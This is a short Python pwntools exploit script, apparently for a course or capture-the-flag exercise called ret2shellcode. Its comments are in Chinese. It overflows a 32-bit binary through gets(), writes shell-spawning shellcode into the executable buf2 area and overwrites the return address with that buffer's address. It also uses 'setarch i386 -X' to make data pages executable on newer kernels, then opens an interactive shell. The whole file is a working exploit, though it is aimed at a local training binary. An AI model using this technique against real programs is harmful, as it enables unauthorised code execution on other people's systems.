#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
ret2shellcode: 把 shellcode 写到可执行的数据区 (buf2)，再跳过去执行。

题目条件:
  - NX disabled（32 位下 READ_IMPLIES_EXEC 会让可读页可执行，.bss 往往 rwxp）
  - main 里 gets(s) 之后 strncpy(buf2, s, 100)
  - buf2 = 0x0804a080（课件地址）

TODO:
  1. gdb 里 `vmmap` 确认 buf2 所在页是 rwxp；不是的话这题的标准解法不成立。
  2. 确认 shellcode 长度 < 100，且不含 0x0a。
"""
from pwn import *
import os

context(arch='i386', os='linux', log_level='debug')

BIN = os.path.join(os.path.dirname(os.path.abspath(__file__)), '..', 'src', 'ret2shellcode')

BUF2   = 0x0804a080
OFFSET = 0x6c + 4


def main():
    shellcode = asm(shellcraft.sh())
    log.info(f'shellcode length = {len(shellcode)}')
    assert len(shellcode) < 100, 'strncpy 只复制 100 字节'
    assert b'\n' not in shellcode, 'gets 会被换行截断'

    payload  = shellcode.ljust(OFFSET, b'A')
    payload += p32(BUF2)

    # Ubuntu 24.04 的内核不再自动给 32 位程序开 READ_IMPLIES_EXEC，
    # .bss 只是 rw-p；用 setarch i386 -X 打开该 personality，
    # 等价于老内核（Ubuntu 16.04）下“可读页可执行”的行为。
    sh = process(['setarch', 'i386', '-X', BIN])
    sh.sendline(payload)
    sh.interactive()


if __name__ == '__main__':
    main()
